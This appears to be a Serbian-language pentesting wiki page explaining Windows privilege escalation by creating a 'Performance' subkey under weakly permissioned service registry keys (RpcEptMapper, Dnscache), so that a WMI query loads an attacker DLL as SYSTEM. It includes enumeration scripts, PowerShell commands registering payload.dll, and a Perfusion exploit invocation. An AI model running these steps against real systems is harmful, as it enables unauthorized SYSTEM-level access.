# <span class="translation-source-anchor" id="appenddataaddsubdirectory-permission-over-service-registry"></span>Dozvola AppendData/AddSubdirectory nad registracionim ključem servisa

{{#include ../../banners/hacktricks-training.md}}

**Originalna objava je** [**https://itm4n.github.io/windows-registry-rpceptmapper-eop/**](https://itm4n.github.io/windows-registry-rpceptmapper-eop/)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="summary"></span>Сажетак

Ako nad registracionim ključem servisa imate samo dozvolu **`Create Subkey`** / **`AppendData/AddSubdirectory`** , to je i dalje dobar trag za eskalaciju privilegija. Obično **ne možete** direktno da prepišete `ImagePath`, `ServiceDll` ili druge postojeće vrednosti, ali možda ipak možete da napravite podključ **`Performance`** unutar:

- **`HKLM\SYSTEM\CurrentControlSet\Services\RpcEptMapper`**
- **`HKLM\SYSTEM\CurrentControlSet\Services\Dnscache`**
- Bilo kog drugog ključa **`HKLM\SYSTEM\CurrentControlSet\Services\<service>`** nad kojim vaš token ima dozvolu **`KEY_CREATE_SUB_KEY`**

Trik je u tome što Windows i dalje podržava nasleđeni model registracije **PerfLib V1** . Ako servis ima podključ **`Performance`** , Windows može da učita DLL odatle kada potrošač brojača performansi zatraži podatke.

Prema Microsoftovoj dokumentaciji, minimalna registracija je:<sup>[[1]](#references)</sup>

```text
HKLM\SYSTEM\CurrentControlSet\Services\<service>\Performance
  Library = C:\Path\payload.dll
  Open    = OpenPerfData
  Collect = CollectPerfData
  Close   = ClosePerfData
```

Dakle, zaključak iz ofanzivne perspektive je: **nemojte odbaciti nalaz o registracionom ključu servisa samo zato što imate samo dozvolu `CreateSubKey`, umesto `SetValue`**.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="why-this-is-enough-for-code-execution"></span>Zašto je ovo dovoljno za izvršavanje koda

Podključ `Performance` obično **ne** postoji podrazumevano za ove servise, tako da vam je potrebna mogućnost **`KEY_CREATE_SUB_KEY`** . Kada ključ postoji i sadrži `Library`/`Open`/`Collect`/`Close`, svaki **potrošač brojača performansi** može da pokrene učitavanje DLL-a.<sup>[[3]](#references)</sup>

Nekoliko važnih detalja:

- Vrednost **`Library`** može da upućuje na **punu putanju DLL-a**.
- DLL mora da izvozi **`OpenPerfData`**, **`CollectPerfData`** i **`ClosePerfData`** i da vraća `ERROR_SUCCESS`.
- Kod se izvršava u **kontekstu potrošača**, **ne nužno u samom procesu ranjivog servisa**.
- U klasičnom slučaju sa `RpcEptMapper` / `Dnscache`, **WMI upit za performanse** može da navede **`wmiprvse.exe`** da učita DLL kao **`NT AUTHORITY\SYSTEM`**.

Zato je ovu mogućnost lako prevideti tokom trijaže: nadređeni ključ servisa nije „u potpunosti upisiv“, ali se i dalje može iskoristiti za napad.

## <span class="translation-source-anchor" id="quick-enumeration"></span>Brza provera

Ručna provera pomoću alata **AccessChk**:

```bash
accesschk.exe -k -w hklm\system\currentcontrolset\services\rpceptmapper
accesschk.exe -k -w hklm\system\currentcontrolset\services\dnscache
```

Primer u PowerShell-u za pronalaženje naloga sa niskim privilegijama koji imaju dozvolu **`CreateSubKey`** nad ključevima servisa:

```powershell
Get-ChildItem HKLM:\SYSTEM\CurrentControlSet\Services | ForEach-Object {
  $weak = (Get-Acl $_.PSPath).Access | Where-Object {
    $_.AccessControlType -eq 'Allow' -and
    ($_.RegistryRights -band [System.Security.AccessControl.RegistryRights]::CreateSubKey) -eq [System.Security.AccessControl.RegistryRights]::CreateSubKey -and
    $_.IdentityReference -match 'Users|Authenticated Users|INTERACTIVE|Network Configuration Operators'
  }
  if ($weak) {
    [pscustomobject]@{Service=$_.PSChildName; Principals=($weak.IdentityReference -join ', '); Rights=($weak.RegistryRights -join '; ')}
  }
}
```

Korisni alati:

- **PrivescCheck**: `Get-ModifiableRegistryPath` je napravljen upravo za otkrivanje ove vrste problema.<sup>[[3]](#references)</sup>
- **SharpUp**: `SharpUp.exe audit ModifiableServiceRegistryKeys`
- **Perfusion**: automatizuje ispuštanje DLL-a, registraciju `Performance`, WMI okidač, dupliranje tokena i čišćenje na starijim ranjivim ciljevima (na primer: `Perfusion.exe -c cmd -i -k Dnscache`).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="abuse-flow"></span>Tok zloupotrebe

Kreirajte potključ `Performance` i popunite potrebne vrednosti:<sup>[[3]](#references)</sup>

```powershell
$svc = 'RpcEptMapper' # or Dnscache / NetBT / another vulnerable service
$k = "HKLM:\SYSTEM\CurrentControlSet\Services\$svc\Performance"
New-Item $k -Force | Out-Null
New-ItemProperty $k -Name Library -Value "$pwd\payload.dll" -PropertyType String -Force | Out-Null
New-ItemProperty $k -Name Open -Value 'OpenPerfData' -PropertyType String -Force | Out-Null
New-ItemProperty $k -Name Collect -Value 'CollectPerfData' -PropertyType String -Force | Out-Null
New-ItemProperty $k -Name Close -Value 'ClosePerfData' -PropertyType String -Force | Out-Null
```

Zatim pokrenite **privilegovani** potrošač performansi. Klasičan primer je WMI upit nad klasama `Win32_Perf*`:<sup>[[3]](#references)</sup>

```powershell
powershell.exe -NoProfile -Command "Get-WmiObject -List | Where-Object { $_.Name -like 'Win32_Perf*' } | Out-Null"
```

Napomene za rad:

- Pokretanje programa **`perfmon.exe`** korisno je za proveru da li je registracija brojača ispravna, ali se time DLL obično učitava samo u **kontekstu vašeg korisničkog naloga**.
- Za stvarni LPE pokrenite **privilegovanog** potrošača, kao što je **WMI**.
- Ako pišete sopstveni exploit, direktno pokretanje programa `cmd.exe` iz DLL-a obično vam daje ljusku u **sesiji 0**. `Perfusion` rešava ovaj problem dupliranjem privilegovanog tokena u proces koji je kreiran u suspendovanom stanju u sesiji napadača.<sup>[[4]](#references)</sup>
- Uskladite arhitekturu DLL-a sa arhitekturom ciljnog potrošača (**x64 na x64 sistemima**).

## <span class="translation-source-anchor" id="version-notes--recent-developments"></span>Napomene o verzijama / nedavna dešavanja

Istorijski gledano, ugrađeni slabi ključevi bili su:<sup>[[4]](#references)</sup>

- **Windows 7 / Windows Server 2008 R2**: `RpcEptMapper` i `Dnscache`
- **Windows 8 / Windows сервер 2012**: `RpcEptMapper`

`Perfusion` navodi da su ažuriranja iz **aprila 2021.** uklonila jednostavan način za eksploataciju na ažuriranim sistemima **Windows 8 / Windows Server 2012**, dok je **Windows 7 / Windows Server 2008 R2** i dalje bio podložan eksploataciji preko **`Dnscache`**.<sup>[[4]](#references)</sup>

Ovaj primitiv **nije samo istorijska zanimljivost**. U **januaru 2025.**, Microsoft je zakrpio srodan problem u AD DS-u, gde su članovi grupe **`Network Configuration Operators`** mogli da kreiraju potključeve pod ključevima **`Dnscache`** i **`NetBT`**, a ista ideja **registracije DLL-a za brojač performansi** mogla je ponovo da se iskoristi za dobijanje privilegija **SYSTEM** na podržanim sistemima.<sup>[[2]](#references)</sup>

Dakle, savremena pouka je opšta: kad god principal sa niskim privilegijama ima dozvolu **`CreateSubKey`** nad **`HKLM\SYSTEM\CurrentControlSet\Services\<service>`**, proverite da li je dovoljan potključ **`Performance`** pre nego što zanemarite nalaz.

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Microsoft Learn - Kreiranje ključa performansi aplikacije](https://learn.microsoft.com/en-us/windows/win32/perfctrs/creating-the-applications-performance-key)
- [2] [BirkeP - Ranjivost podizanja privilegija u uslugama domena Active Directory (CVE-2025-21293)](https://birkep.github.io/posts/Windows-LPE/)
- [3] [itm4n - Neispravne dozvole registra za uslugu Windows RpcEptMapper, koje omogućavaju podizanje privilegija](https://itm4n.github.io/windows-registry-rpceptmapper-eop/)
- [4] [itm4n - Perfusion (exploit za ranjivost dozvola ključa registra RpcEptMapper)](https://github.com/itm4n/Perfusion)

{{#include ../../banners/hacktricks-training.md}}
